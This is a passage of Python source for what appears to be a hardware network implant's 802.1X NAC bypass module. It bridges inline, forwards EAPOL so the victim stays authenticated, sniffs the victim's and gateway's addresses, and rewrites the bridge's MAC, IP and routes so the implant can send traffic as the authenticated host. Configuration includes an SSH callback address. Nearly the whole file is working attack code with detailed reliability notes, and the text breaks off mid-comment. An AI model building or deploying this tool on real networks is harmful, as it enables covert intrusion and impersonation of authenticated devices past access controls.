#!/usr/bin/env python3
"""
802.1X NAC bypass for the Raccoon Implant.

Technique (inline transparent bridge):
  [Switch] ←eth0— [Raccoon Pi] —eth1→ [Authenticated Device]

Phase 1 — Passive: bridge forwards all traffic including EAPOL (0x888E)
          so the downstream device stays authenticated.
Phase 2 — Discovery: sniff traffic on the bridge to learn the downstream
          device's MAC, IP, and the gateway MAC.
Phase 3 — Active: apply ebtables/iptables rules so the implant can
          originate its own traffic using the victim's MAC+IP while
          still forwarding the victim's real traffic transparently.

Based on:
  - https://github.com/scipag/nac_bypass
  - https://github.com/p292/NACKered
"""

import logging
import re
import shlex
import subprocess
import threading
import time
from typing import Optional

logger = logging.getLogger("raccoon.nac")

# This sequence's own DHCP client files. Both of the files dhclient keeps
# -- the pid and the leases -- are per-invocation state, and both of this
# project's clients used the defaults: so they shared
# `/var/run/dhclient.pid`, and `dhclient -r` ends whatever that names,
# which made the teardown here kill the *radio rung's* client and leave
# this one renewing a lease taken under the host's identity. `/run` is
# tmpfs on the images this ships on, so neither file survives a reboot;
# the default lease file is mode 0644 under `/var/lib/dhcp` and names
# the address this implant took as the host, its gateway and its
# resolver.
# Longer than dhclient's own 60 s give-up, so that the client's answer
# is what ends this and the deadline is only the backstop; and shorter
# than rung 4's own 240 s watch, so a wedged client is killed before the
# poller gives up on the sequence.
# How long the sequence waits for the host's own 802.1X exchange after
# EAPOL forwarding goes in. **A constant because the deadline's
# arithmetic adds it**: `_SEQUENCE_DEADLINE` must cover
# `_NAC_AUTH_PAUSE` + the two capture caps + `_NAC_DHCP_TIMEOUT`, and
# the test that computes that sum wrote this `10` out as a literal of
# its own -- so changing `time.sleep(10)` to 60 made the real forward
# path 240 s, equal to the deadline, with the suite still asserting
# 190. The mutation survived.
_NAC_AUTH_PAUSE = 10

# The widest prefix a *derived* netmask may be, before the static arm
# stops believing it and asks DHCP instead.
#
# **Because the derivation was clamped at the top and not at the
# bottom.** `_covering_prefix` answers `32 - (a ^ b).bit_length()`,
# which is 0 for a host at `10.20.3.57` and a "gateway" at
# `192.168.1.1` or `172.16.0.1` -- ordinary RFC 1918 addresses out of a
# different block. Measured on a real kernel: `ip addr replace
# 10.20.3.57/0` is **accepted**, creates no connected route at all, and
# the rung's next command answers "Error: Nexthop has invalid gateway."
# A /6 does not refuse and is worse -- it claims `8.0.0.0/6` on-link on
# the bridge, 67 million addresses including the whole of 10/8, on an
# 802.1X port under an authenticated host's MAC.
#
# 16 because a single broadcast domain is not wider than that. A
# derivation below it is not a netmask to invent: it says the address
# ARP offered as the gateway is **not on the host's segment**, which is
# a discovery failure. So the static pair is dropped and the DHCP arm
# runs, which reads the real mask and the real router off the server
# instead of deriving either.
_NAC_WIDEST_SEGMENT = 16
_NAC_DHCP_TIMEOUT = 90
_NAC_DHCP_PID = "/run/raccoon-nac.pid"
_NAC_DHCP_LEASE = "/run/raccoon-nac.leases"
# The status flags `ip route show` prints and `ip route replace` refuses.
# `linkdown` is the one that matters -- every route whose output device
# has no carrier carries it, which is the bridge's state through most of
# this sequence -- and the others are its siblings in iproute2's own
# printer, dropped for the same reason rather than waiting to be
# discovered one at a time in the field.
_ROUTE_STATUS_TOKENS = ("linkdown", "dead", "offload", "trap",
                        "offload_failed", "rt_offload", "rt_trap")
# `ip route`'s route types, which come *before* the destination:
# `unreachable default` is a default route. Taken from iproute2's
# `rtnl_rtntype_a2n`.
_ROUTE_TYPES = ("unicast", "local", "broadcast", "anycast", "multicast",
                "throw", "unreachable", "prohibit", "blackhole", "nat",
                "xresolve", "none")


def _lease_fields(path: str):
    """`(address, prefix, router)` from a dhclient lease file.

    A copy of `beacon.py`'s `_radio_lease`, held against it by a test,
    for the reason that file states about every copy in this project:
    `beacon.py` is served as source to drop-box builds and may not
    import from the repository, and this module may not import *it*
    either -- that would pull the whole beacon into a component that
    needs fifteen lines.

    It is needed because the client runs with `-sf /bin/true`: dhclient's
    own script installs the address, and it answers a **release** with
    `ip -4 addr flush dev <iface>`, which would take every address on the
    bridge -- including the one an operator manages this implant on --
    and nothing can put that back. So the lease is read and the address
    installed by hand, exactly as the radio rung does it.

    Per `lease {` block, which is the other reader's rule and the reason
    it has one: the newest `fixed-address` with the newest subnet mask
    found anywhere in the file is an address paired with the mask of a
    network it was never on.
    """
    try:
        with open(path, "r") as handle:
            text = handle.read()
    except OSError:
        return "", 24, ""
    address = router = ""
    prefix = 24
    for line in text.splitlines():
        line = line.strip().rstrip(";")
        if line.startswith("lease ") or line == "lease":
            address = router = ""
            prefix = 24
        elif line.startswith("fixed-address "):
            address = line.split(None, 1)[1].strip()
        elif line.startswith("option routers "):
            router = line.split(None, 2)[2].strip().split(",")[0].strip()
        elif line.startswith("option subnet-mask "):
            mask = line.split(None, 2)[2].strip()
            try:
                bits = sum(bin(int(part)).count("1")
                           for part in mask.split("."))
            except ValueError:
                continue
            if 0 < bits <= 32:
                prefix = bits
    # Each field refused on its own, which is the other reader's rule:
    # a lease with a good router and a nonsense address answers with the
    # router and no address, and the caller treats "no address" as the
    # failure it is. Checked against ASCII digits rather than
    # `str.isdigit`, which answers True for Unicode digits -- so a
    # fullwidth "１２７" would otherwise reach `ip addr replace` as
    # something nobody typed.
    if not _is_ipv4(address):
        address = ""
    if not _is_ipv4(router):
        router = ""
    return address, prefix, router


def _is_group_mac(mac: str) -> bool:
    """Whether `mac` has the group bit set, so nobody's unicast address.

    **A next hop is never a group address**, and
    `_discover_from_a_syn`'s guard refused only the broadcast address,
    this implant and the sender. Measured through the real reader:
    `02:aa:bb:cc:dd:01 > 33:33:00:00:00:16` and `> 01:00:5e:00:00:fb`
    both came back as the host's next hop.

    **Reachable only by forging, and an earlier version of this
    paragraph said otherwise.** It claimed libpcap computes `tcp[13]`
    from a fixed offset, so that an 802.1Q tag would shift every header
    and let non-TCP frames through on a trunk port. Measured, twelve
    frames on a veth against the shipped filter -- three tagged IPv4
    SYNs, three untagged, three IPv6 SYNs, three tagged neighbour
    solicitations: **six matched, the tagged and untagged IPv4 SYNs,
    and nothing else.** Linux hands libpcap the de-tagged frame and
    tcpdump re-prints the tag, so the offsets are intact; the compiled
    program checks `0x800` and has no test for `0x86dd` or `0x8100` at
    all.

    The guard stays, because a forged frame can still carry a group
    destination and this costs one comparison. What is corrected is the
    reason: it is not a shape the wire produces on its own.

    What it cost: the ARP arm then accepts no other source as the
    gateway, no ARP frame has a multicast sender, so the static pair is
    silently dropped and `configure_network` falls to DHCP -- which
    takes a **second** address under the host's MAC on an 802.1X port
    rather than sharing the one it already has.
    """
    first = (mac or "").split(":")[0]
    try:
        return bool(int(first, 16) & 1)
    except ValueError:
        return False


def _covering_prefix(first: str, second: str) -> Optional[int]:
    """The longest prefix length that holds both addresses, or None.

    **Because the static arm hardcoded `/24`.** `ip route replace
    default via <gateway> dev <bridge>` needs the gateway to be
    on-link, and a corporate segment is routinely /22 or /16 with the
    gateway outside the host's /24. Measured on a real kernel: with
    `10.20.3.57/24` on the bridge the command answers "Error: Nexthop
    has invalid gateway." and leaves **no default route**; with
    `10.20.3.57/22` the same command is accepted.

    That mattered because the sequence recorded the route as installed
    either way, so the one-shot irreversible rung completed, `_phase`
    became `active`, `trigger.taken(..., started=True)` wrote the only
    durable record of the move -- and the device had no way out. The
    DHCP arm reads the real mask out of the lease and carries a long
    comment about exactly this; the static arm, which has no lease to
    read, assumed.

    There is no netmask to read on the static arm, so one is *derived*:
    the two addresses must share a network for the gateway to be
    on-link at all, and the longest prefix that holds both is
    `32 - (a ^ b).bit_length()`. For `10.20.3.57` and `10.20.0.1` that
    is 22, which is what the kernel accepts.

    None when either side is not a dotted quad, or when the two are
    equal -- a gateway at the host's own address is not a segment this
    can reason about.
    """
    if not (_is_ipv4(first) and _is_ipv4(second)):
        return None
    def packed(value):
        total = 0
        for part in value.split("."):
            total = (total << 8) | int(part)
        return total
    difference = packed(first) ^ packed(second)
    if difference == 0:
        return None
    return 32 - difference.bit_length()


def _is_ipv4(value: str) -> bool:
    """Whether `value` is a dotted-quad address and nothing else."""
    parts = (value or "").split(".")
    if len(parts) != 4:
        return False
    for part in parts:
        if not part or len(part) > 3:
            return False
        if any(character not in "0123456789" for character in part):
            return False
        if int(part) > 255:
            return False
    return True


def _run(cmd: str, check: bool = True,
         timeout: Optional[int] = None) -> subprocess.CompletedProcess:
    logger.debug("exec: %s", cmd)
    return subprocess.run(
        shlex.split(cmd),
        capture_output=True,
        text=True,
        check=check,
        timeout=timeout,
    )


def _sysctl_value(name: str) -> Optional[str]:
    """One sysctl's current value, or None if it cannot be read.

    So that a setting this sequence raises is put back to what it was
    rather than to the kernel's default: an operator who had already
    turned it on is not asking for it to be turned off by a teardown.
    """
    try:
        done = _run("sysctl -n %s" % name, check=False)
    except Exception as exc:                        # pragma: no cover
        logger.debug("%s could not be read: %s", name, exc)
        return None
    value = (done.stdout or "").strip()
    return value if done.returncode == 0 and value else None


def _keep_addr_path(device: str) -> str:
    """Where the kernel keeps one device's `keep_addr_on_down`.

    A path and **not** a `sysctl` name, because a device name can carry
    a dot: `sysctl -w net.ipv6.conf.br0.100.keep_addr_on_down=1` is
    translated to `/proc/sys/net/ipv6/conf/br0/100/keep_addr_on_down`,
    which does not exist, and `sysctl` answers "cannot stat" with exit
    1 -- measured. A VLAN interface on the bridge is exactly the device
    this setting has to be made for, so the dotted form silently did
    nothing on the one case it was added for. procps also takes a `/`
    where the name has a dot, which works and is procps'; the file is
    the kernel's.
    """
    return "/proc/sys/net/ipv6/conf/%s/keep_addr_on_down" % device


# What `_keep_addr_read` answers for a device that is **not there any
# more** -- an operator or `systemd-networkd` removing a VLAN child of
# the bridge between two stops.
#
# A separate answer from `None`, because `stop()` treats the two
# differently and must: a device that is gone carries nothing of this
# rung's, so it is not residue; a device that is present but whose
# sysctl could not be *read* may still carry this rung's `1`, and
# dropping it from the ledger would let the teardown answer "torn down"
# over a setting it left behind. One `None` for both made the second
# case report the first, which is the lie the surrounding ledger exists
# to prevent -- narrowed to an input class rather than removed.
_GONE = "gone"


def _keep_addr_read(device: str) -> Optional[str]:
    """`keep_addr_on_down` for one device.

    Its value, `_GONE` if the device is not there, or None if it is
    there and cannot be read.

    So that a setting this sequence raises is put back to what it was
    rather than to the kernel's default: an operator who had already
    turned it on is not asking for it to be turned off by a teardown.

    **Three answers and not two.** `ENOENT` is a device that no longer
    exists, and every other `OSError` -- `EACCES` under
    `ProtectKernelTunables`, `EINTR`, an I/O error -- is a device that
    does exist and whose setting this rung may still be holding at 1.
    The caller cannot tell those apart from one `None`, and `stop()`
    has to.
    """
    try:
        with open(_keep_addr_path(device), "r") as handle:
            value = handle.read().strip()
    except FileNotFoundError:
        logger.debug("%s is gone", _keep_addr_path(device))
        return _GONE
    except NotADirectoryError:
        # The parent went away, which is the same thing: `/proc/sys/net/
        # ipv6/conf/<device>/` is a directory per device.
        logger.debug("%s has no directory any more",
                     _keep_addr_path(device))
        return _GONE
    except OSError as exc:
        logger.debug("%s could not be read: %s", _keep_addr_path(device), exc)
        return None
    return value or None


def _keep_addr_write(device: str, value: str) -> bool:
    """Set one device's `keep_addr_on_down`. Never raises."""
    try:
        with open(_keep_addr_path(device), "w") as handle:
            handle.write("%s\n" % value)
        return True
    except OSError as exc:
        logger.debug("%s could not be written: %s",
                     _keep_addr_path(device), exc)
        return False


def _run_quiet(cmd: str, timeout: Optional[int] = None) -> bool:
    """One command, swallowing its exit status. Never raises.

    **Never raises for real now.** It caught `subprocess.TimeoutExpired`
    and nothing else, so a missing binary -- `ebtables`, `arptables`,
    `macchanger`; the project's own first-boot check does not look for
    all of them -- came out of here as `FileNotFoundError`, measured.
    Every sibling reader in this file wraps `_run` in `except
    Exception`, and the one called thirty times through the teardown did
    not: a raise between the rules coming out and `_go_live()` leaves
    this implant's own output dropped on the bridge and both member
    interfaces for good, which
    is the harm `_go_live()`'s position exists to prevent.

    `timeout` is for the one command here that waits on the network:
    `dhclient` in the foreground. Everything else answers at once, and
    this sequence runs on a thread of its own that `stop()` can only ask
    to finish -- a `subprocess.run` with no deadline cannot be
    interrupted at all, so a wedged client would leave the identity
    half-taken for ever. The radio rung has the same deadline for the
    same reason, and its page says so.
    """
    try:
        r = _run(cmd, check=False, timeout=timeout)
    except subprocess.TimeoutExpired:
        logger.error("%s did not finish within %ss and was killed",
                     cmd.split()[0], timeout)
        return False
    except (OSError, subprocess.SubprocessError) as exc:
        logger.error("%s could not be run: %s", cmd.split()[0], exc)
        return False
    return r.returncode == 0


def _bridge_devices(bridge: str):
    """The bridge, and every device the kernel says hangs off it.

    `ip link set <bridge> down` deletes the routes through its **VLAN
    children** as well, because a child goes down with its parent.
    Measured: a route via `br0.100` is gone after the bounce, and a route
    via `br01` -- a different bridge whose name starts with the same
    three characters -- is still there. So the device test is the
    kernel's own statement of parentage, the `br0.100@br0` form in `ip -o
    link show`, and not a substring of the name: a tagged management
    network on the bridge is exactly the configuration this device meets,
    and a substring test would have kept the neighbouring bridge's routes
    instead of the children's.

    **A child of a child counts too**: `br0.100.200@br0.100` names its
    parent and not the bridge, and the whole stack goes down with the
    bridge. `ip -o link show` prints devices in ifindex order and a child
    is always created after its parent, so one pass over the list in
    order finds the stack.
    """
    found = [bridge]
    try:
        done = _run("ip -o link show", check=False)
    except Exception as exc:                        # pragma: no cover
        logger.debug("the device list could not be read: %s", exc)
        return found
    for line in (done.stdout or "").splitlines():
        parts = line.split(":")
        if len(parts) < 2:
            continue
        child, _, parent = parts[1].strip().partition("@")
        if parent in found and child and child not in found:
            found.append(child)
    return found


def _route_entries(text: str):
    """One spec per route, with a multipath route's legs joined onto it.

    `ip route show` prints a multipath route as a head line and one
    tab-indented `nexthop ...` line per leg, and neither half on its own
    is a spec `ip route replace` takes -- the head answers "No such
    device". Joined, they are: measured on iproute2 6.1, a route with
    one leg through the bridge and one elsewhere came back from
    `10.55.0.0/16 nexthop via ... dev br0 weight 1 nexthop via ... dev
    dummy0 weight 1` exactly as it was. So the legs are joined rather
    than the route being given up on, which is what this did first.
    """
    entries = []
    for line in text.splitlines():
        spec = line.strip()
        if not spec:
            continue
        if spec.startswith("nexthop ") and entries:
            entries[-1] = "%s %s" % (entries[-1], spec)
        else:
            entries.append(spec)
    return entries


def _route_destination(spec: str) -> str:
    """The destination `spec` is about, past any route type.

    `unreachable default` is a default route, and `ip route replace
    default via <gw> dev <bridge>` -- which `configure_network` runs --
    replaces it. Reading the first token only would have missed it, and
    an earlier form of this refused it as unreplayable: `ip route
    replace unreachable default` is accepted, measured.
    """
    parts = spec.split()
    if parts and parts[0] in _ROUTE_TYPES:
        parts = parts[1:]
    return parts[0] if parts else ""


def _route_through(spec: str, devices) -> bool:
    """Whether `spec` names one of `devices`, as a device and not as text.

    `" dev br0" in spec` is True of `dev br0.100` and of `dev br01`, and
    the three are three different devices: the first is destroyed by the
    bounce with the bridge, the second is too, and the **third is not**.
    Measured.
    """
    parts = spec.split()
    return any(parts[index + 1] in devices
               for index, token in enumerate(parts[:-1]) if token == "dev")


def _replayable_route(spec: str) -> str:
    """`spec` without the tokens `ip route show` prints and `replace` refuses.

    Measured on iproute2 6.1 against a real kernel, both of these
    answered the *whole* spec with an error, so the route was silently
    lost by a teardown whose log said it had been put back:

      * `linkdown`, printed for every route whose output device has no
        carrier -- which is the bridge's state for most of this sequence
        and all of a cold boot -- answers `either "to" is duplicate, or
        "linkdown" is a garbage`;
      * `expires 599sec`, printed for every route with a lifetime, which
        on a dual-stack segment is every RA-derived route, answers
        `argument "599sec" is wrong: "expires" value is invalid`.

    The status flags are dropped. `expires` keeps its number, because
    `expires 599` *is* taken -- so the route comes back with the
    lifetime it had left rather than as a permanent one. A route read in
    the last second of its lifetime prints `expires 0sec`, and `expires
    0` installs it with **no** lifetime at all -- measured -- so that
    one is put back with a second, which is what it had.
    """
    kept = []
    parts = spec.split()
    index = 0
    while index < len(parts):
        token = parts[index]
        if token in _ROUTE_STATUS_TOKENS:
            index += 1
            continue
        if (token == "expires" and index + 1 < len(parts)
                and parts[index + 1].endswith("sec")):
            seconds = parts[index + 1][:-3]
            kept.extend([token, "1" if seconds in ("", "0") else seconds])
            index += 2
            continue
        kept.append(token)
        index += 1
    return " ".join(kept)


def _displaced_routes(bridge: str):
    """Every route this sequence is about to destroy, as `ip route replace`
    takes it.

    Two readings, **neither of them filtered by device**, which is the
    third shape of this function and the first that works. Two different
    commands destroy routes here:

      * `ip route replace default` deletes the main table's default
        route silently -- whatever device it is on, so that one is kept
        even when the bridge is not in it;
      * `ip link set <bridge> down` deletes **every** route whose device
        is the bridge **or one of its children**, in **every** table and
        of either family. Measured: a `table 100` default through the
        bridge is gone after the bounce, so is a route through a VLAN
        interface on the bridge, and a `dev`-filtered read cannot see a
        multipath route at all.

    A `dev`-filtered read also does not print `dev`, because the device
    is the filter -- so the second form of this read the routes and
    could not replay one of them, and re-emitting the device by hand
    then produced two spellings of the same route. An unfiltered
    `table all` read prints the device on every line, so nothing has to
    be put back by hand and nothing is read twice.

    `proto kernel` entries are skipped: those are the connected routes
    the kernel re-adds by itself when the address comes back, including
    the local table's `local` and `broadcast` entries, which are all
    `proto kernel` -- measured, both families.

    Each entry is `(family_flag, spec)`, so the teardown can replay an
    IPv6 route with `ip -6`. The two families are read with `-4` and
    `-6` **explicitly**, because `ip route show table all` with no
    family dumps both and the flag could then only be guessed from the
    text. Never raises: a missing `ip` leaves the list empty, and an
    empty list restores nothing -- which is the state the device was in.
    """
    found = []
    devices = _bridge_devices(bridge)
    for flag, command in (("", "ip -4 route show table all"),
                          ("-6", "ip -6 route show table all")):
        try:
            done = _run(command, check=False)
        except Exception as exc:                    # pragma: no cover
            logger.debug("%s could not be read: %s", command, exc)
            continue
        for entry in _route_entries(done.stdout or ""):
            if "proto kernel" in entry:
                continue
            # The two things the sequence destroys, and nothing else: a
            # route through the bridge or one of its children, and the
            # main table's default route wherever it points.
            if not (_route_through(entry, devices)
                    or (_route_destination(entry) == "default"
                        and " table " not in entry)):
                continue
            spec = _replayable_route(entry)
            # **A route the teardown cannot put back must not be one it
            # claims to have kept.** A route through a nexthop *object*
            # prints as `nhid 5 via ... dev ...`, which `ip route
            # replace` answers "Nexthop specification and nexthop id are
            # mutually exclusive" to -- and the object itself does not
            # survive the bounce either, measured, so there is nothing
            # to point a restored route at. A spec with no device, no
            # gateway and no route type is a multipath head whose legs
            # did not reach this function.
            why = ""
            if " nhid " in " %s " % spec:
                why = ("it goes through an `ip nexthop` object, which the "
                       "bridge going down destroys as well")
            elif (" dev " not in spec and " via " not in spec
                    and len(spec.split()) == 1):
                why = ("it has no device, no gateway and no route type, so "
                       "it is a multipath head whose legs were not read "
                       "with it")
            if why:
                logger.warning(
                    "nac_bypass: %r is a route this teardown cannot put "
                    "back: %s. The bridge going down will delete it",
                    spec, why)
                continue
            found.append((flag, spec))
    return found


class NACBypass:
    """Manages an 802.1X NAC bypass on a transparent bridge."""

    def __init__(self, config: dict):
        net = config["network"]
        nac_cfg = config.get("nac_bypass", {})

        self.upstream = net["upstream_iface"]
        self.downstream = net["downstream_iface"]
        self.bridge = net["bridge_name"]

        self.victim_mac: Optional[str] = None
        self.victim_ip: Optional[str] = None
        self.gateway_mac: Optional[str] = None
        self.gateway_ip: Optional[str] = None
        self.implant_mac: Optional[str] = None

        self.discovery_timeout = nac_cfg.get("discovery_timeout", 120)
        self.ssh_callback_ip = nac_cfg.get("ssh_callback_ip", "")
        self.ssh_callback_port = nac_cfg.get("ssh_callback_port", 22)
        self.nat_port_range = nac_cfg.get("nat_port_range", "61000-62000")

        self._running = False
        self._phase = "idle"
        # Whether this sequence ever began **installing** anything: set
        # where the first rule goes in, and never cleared, because it is
        # a historical fact about this object and not a state. The way
        # out's rung-4 deadline reads it to tell "the bridge was asked
        # for the host's address and refused" from "the sequence never
        # got that far", and neither `victim_mac` -- set two steps
        # earlier, at discovery -- nor `_phase` can answer that:
        # `stop()` ends at `_phase = "idle"`, the same phase as "never
        # started".
        self._rewrite_attempted = False
        # Whether the bridge ever really wore the host's MAC. Never
        # cleared: see `apply_rewrite_rules`.
        self._mac_moved = False
        # One teardown at a time: see `stop`.
        self._teardown_lock = threading.Lock()
        # The address the three `iptables SNAT` rules actually rewrite
        # to, which is **not** always `victim_ip`: `configure_network`
        # may refuse the static pair and take a DHCP lease instead, and
        # then those rules point at an address the bridge does not
        # hold. See `_snat_rules`.
        self._snat_ip = None
        # What a teardown could not undo, as sentences for whoever
        # recovers the device. Declared here with its siblings rather
        # than created inside `stop()`, so a reader of this list sees
        # every field that answers for the device's state.
        self._teardown_left = []
        # And whether something is installed **now**, which is the
        # present-tense question a teardown has to ask. The two differ in
        # exactly the state that matters: the read-back refusal and the
        # `_running` check in `apply_rewrite_rules` both tear down and
        # leave the historical flag true, and a teardown keyed on *that*
        # took the bridge down, re-addressed it and brought it up with
        # nothing in the tables -- which is the downstream host's
        # forwarding, for three commands, for nothing.
        self._installed = False
        # What `configure_network` put on the bridge, so that `stop()`
        # can take exactly that off again. It is the *second half* of
        # taking the identity -- the first is the MAC -- and `stop()`
        # undid only the first: `ip link set <bridge> down` does not drop
        # an IPv4 address, so the host's own address, its default route
        # and a detached `dhclient` survived the teardown whose log line
        # says the bridge is transparent again.
        self._address_taken = None
        self._route_taken = None
        # **Every gateway this object has ever routed through**, and not
        # only the newest. `_route_taken` holds the newest one, which is
        # what `stop()` deletes -- but the "is this route mine?" filter
        # below needs the whole history: two climbs with different
        # gateways (a DHCP lease naming a different router, or a
        # re-discovered host on another segment) leave the *first*
        # climb's route in the table when its `del` was refused, and a
        # filter that only knows the newest adopts it as the operator's.
        # Appended in `configure_network`, dropped on a successful `del`
        # -- the same "only what really went away is forgotten" rule the
        # route ledger follows.
        self._routes_taken = []
        self._lease_taken = False
        # Every route this sequence destroys, as `ip` printed it, so
        # that `stop()` can put each back with the right family. See
        # `_displaced_routes`.
        self._route_displaced = []
        # And what `keep_addr_on_down` was on the bridge **and on each of
        # its children**, before the sequence raised it, so the teardown
        # leaves each operator's own setting rather than one default for
        # all of them.
        self._keep_addr_was = None
        # Devices this rung set `keep_addr_on_down=1` on and whose
        # original value it could not read. Kept apart from the ledger
        # above because there is nothing to put back -- see
        # `apply_rewrite_rules` -- only something to name.
        self._keep_addr_blind = set()
        # The same for `net.bridge.bridge-nf-call-iptables`, which the
        # teardown used to set to 0 whatever it had been.
        self._bridge_nf_was = None
        # And the address the bridge had before this sequence changed it,
        # read out of sysfs at the moment of the change. See `stop()`.
        self._mac_taken = None

    # ── Phase 1: EAPOL forwarding ──

    def enable_eapol_forwarding(self):
        """Allow 802.1X EAPOL frames to traverse the bridge (normally dropped)."""
        logger.info("Phase 1 — enabling EAPOL forwarding on bridge %s", self.bridge)

        eapol_group = "01:80:c2:00:00:03"
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j DROP")

        # **Deleted before it is appended**, because the delete above
        # names a *different* rule: it removes a `-j DROP`, and this
        # appends a `-j ACCEPT`, so nothing ever took the ACCEPT out
        # again. This method runs at the first line of `_run_sequence`
        # and at the end of every `stop()`, and the way out's rung 4
        # re-runs the whole sequence at **every boot** of a device whose
        # identity it has taken -- so the rule set grew by at least two
        # ACCEPTs per boot, for ever, on the bridge's own forwarding
        # path. `ebtables -L` on a recovered device counted this
        # implant's reboots. A delete of a rule that is not there is a
        # non-zero exit and nothing else, which `_run_quiet` swallows.
        _run_quiet(f"ebtables -t filter -D FORWARD -d {eapol_group} -j ACCEPT")

        _run(
            f"ebtables -t filter -A FORWARD -d {eapol_group} -j ACCEPT",
            check=False,
        )

        # Allow all group addresses that 802.1X may use
        try:
            with open("/sys/class/net/{}/bridge/group_fwd_mask".format(self.bridge), "w") as f:
                f.write("8")  # bit 3 = 01:80:c2:00:00:03
        except (FileNotFoundError, PermissionError):
            _run_quiet(
                f"ip link set {self.bridge} type bridge group_fwd_mask 8"
            )

        logger.info("EAPOL forwarding enabled")
        self._phase = "eapol"

    # ── Phase 2: passive discovery ──

    def discover_hosts(self) -> bool:
        """Sniff ARP/IP traffic to learn victim MAC+IP and gateway MAC+IP."""
        logger.info("Phase 2 — discovering hosts (timeout %ds)", self.discovery_timeout)
        self._phase = "discovery"

        self.implant_mac = self._get_iface_mac(self.upstream)

        victim_mac, next_hop, next_hop_dests = self._discover_from_a_syn()
        if not victim_mac:
            logger.error("Could not discover downstream device MAC")
            # **And say so in the phase.** `status` reported
            # `discovery` for the life of the process after this
            # returned False -- measured -- so an operator reading it
            # saw a sequence still looking for a host it had given up
            # on minutes earlier, which is `nac_bypass`'s own
            # documented common case and often *why* the port went
            # quiet.
            self._phase = "no-host"
            return False
        self.victim_mac = victim_mac
        logger.info("Victim MAC: %s", self.victim_mac)

        # **The next hop the host itself uses, when its own traffic
        # showed one.** See `_discover_from_a_syn`: the destination MAC
        # of the host's SYN is the MAC its default route resolves to,
        # which is an observation. The ARP arm's gateway is whichever
        # sender ARPed last, which on an access VLAN is a colleague's
        # desktop as often as the router -- so when there is an observed
        # next hop, the ARP capture is only asked for *that* MAC's
        # address and not for a candidate of its own.
        gw_mac, gw_ip, victim_ip = self._discover_via_arp(
            next_hop, next_hop_dests)
        if victim_ip:
            self.victim_ip = victim_ip
            logger.info("Victim IP: %s", self.victim_ip)
        if gw_mac:
            self.gateway_mac = gw_mac
            self.gateway_ip = gw_ip
            # **One reading, and it is a proof.** Two clauses stood
            # here -- an observed next hop, and "the last ARP sender
            # that was not the host, which is a guess" -- and the guess
            # is gone: `_discover_via_arp` reports a gateway only when
            # the wire proved one. Worse, the "confirmed by the address
            # that MAC claims for itself" clause fired for a MAC the
            # same function had just logged as *refused*, because it
            # tested `gw_mac == next_hop` and the fallback return was
            # unfiltered. Which proof it was is the line above this one
            # in the journal.
            logger.info(
                "Gateway MAC: %s  IP: %s (proved by this host's own "
                "traffic -- see the line above for which proof)",
                self.gateway_mac, self.gateway_ip)

        if not self.victim_ip:
            logger.warning("Victim IP not found — L3 rewriting will be limited")
        if not self.gateway_mac:
            logger.warning("Gateway MAC not found — L2 egress rewriting disabled")

        self._phase = "discovered"
        return True

    def _get_iface_mac(self, iface: str) -> Optional[str]:
        r = _run(f"ip link show {iface}", check=False)
        m = re.search(r"link/ether ([0-9a-f:]{17})", r.stdout)
        return m.group(1) if m else None

    def _discover_downstream_mac(self) -> Optional[str]:
        """Capture first TCP SYN on the downstream interface to get the victim MAC."""
        victim, _next_hop, _dests = self._discover_from_a_syn()
        return victim

    def _discover_from_a_syn(self) -> tuple:
        """`(victim_mac, next_hop_mac)` from one of the host's own SYNs.

        **The second MAC was thrown away, and it is the one thing on
        this wire that names the gateway without guessing.** `tcpdump
        -e` prints `src > dst`, and for a SYN the host sends to anything
        off its own segment the destination is the **next hop** -- the
        MAC the host's own default route resolves to. Measured on a real
        interface:

            6a:f2:3d:eb:6d:99 > 46:c3:8d:90:99:66, ethertype IPv4
            (0x0800), length 74: 172.17.0.3.53190 > 1.1.1.1.443:
            Flags [S], ...

        and `ip neigh` on the same host: `172.17.0.1 dev eth0 lladdr
        46:c3:8d:90:99:66 REACHABLE`, with `default via 172.17.0.1`.
        The gateway, observed, from a frame this method was already
        capturing.

        Why it matters: `_discover_via_arp`'s gateway arm takes
        *whichever sender ARPed last* that is not the host, and on an
        access VLAN every workstation's requests are broadcast and reach
        the tap. So the rung's default route could be pointed at a
        colleague's desktop -- and in the ordinary same-subnet case `ip
        route replace default via <a workstation>` **succeeds**, so
        `_route_taken` is set, the phase is `active`, the trigger
        records a take, and every packet sent under the authenticated
        host's identity goes to a workstation's MAC and dies. The
        one-shot spent on a default route pointing at a printer.

        **The direction is the capture's, because the frame cannot say
        it.** This docstring used to claim the destination was "refused
        when it is ... the host itself -- the last being a SYN
        *towards* the host rather than from it", and the code refused
        `destination == source`, which is a different test and never
        that one. There was no direction test at all, and `victim_mac`
        is not known yet here, so there could not be: the reader
        attributed `macs[0]` to the host unconditionally.

        Two things the capture now says instead, each measured on a
        real bridge with the two sides in network namespaces:

          * `-Q in` -- frames **arriving** on the downstream port, which
            are the ones the host's side sent. A SYN from outside
            *towards* the host is forwarded *out* of that port, so it is
            excluded: measured, 1 frame for the host's own SYN and 0 for
            one addressed to it. The filter primitive `inbound` is not
            the same thing and did not match the host's own frame at
            all -- also measured, so the flag and not the keyword.
          * `tcp[13] & 18 == 2` -- SYN and **not** ACK. The shipped
            `tcp[13] & 2 != 0` matched a SYN-**ACK** too, and with `-c
            1` taking whichever frame came first that is every
            *response* to every connection the host makes. Measured
            against a crafted pcap: the old filter matched 2 of 2
            frames, the new one 1 of 2, and the one it keeps is the
            SYN.

        What the old pair cost: for an inbound frame the two identities
        came out exactly swapped, so the bridge took the **default
        gateway's** MAC and IPv4 address and pointed the device's only
        default route at the authenticated workstation. The same
        outcome round 52 called Critical for `_discover_via_arp`,
        through the reader written to replace it.

        The destination is still refused when it is the broadcast
        address, this implant, the sender itself, or any group address.

        None for the next hop when the capture showed nothing usable.
        That is not a failure: `discover_hosts` then falls back to the
        ARP arm and says in its log that the gateway is the last sender
        and not an observed next hop, and `configure_network` refuses a
        netmask derived from an address off the segment.
        """
        # **A tagged SYN matches, and an earlier version of this
        # comment said it does not.** It claimed `tcp[13]`'s fixed
        # offset meant a trunk port's 802.1Q tag shifted every header,
        # so the rung would simply refuse there. Measured on a veth
        # with twelve frames: the three tagged IPv4 SYNs matched
        # alongside the three untagged ones, because Linux hands
        # libpcap the de-tagged frame -- tcpdump re-prints the tag,
        # which is what made the claim look true in a capture. So this
        # filter works on a trunk port as well as an access port, and
        # an operator who read that comment was told the rung is inert
        # on a trunk when it is not.
        #
        # What the filter really cannot see is **IPv6**: the compiled
        # program tests `0x800` and has no check for `0x86dd`, and the
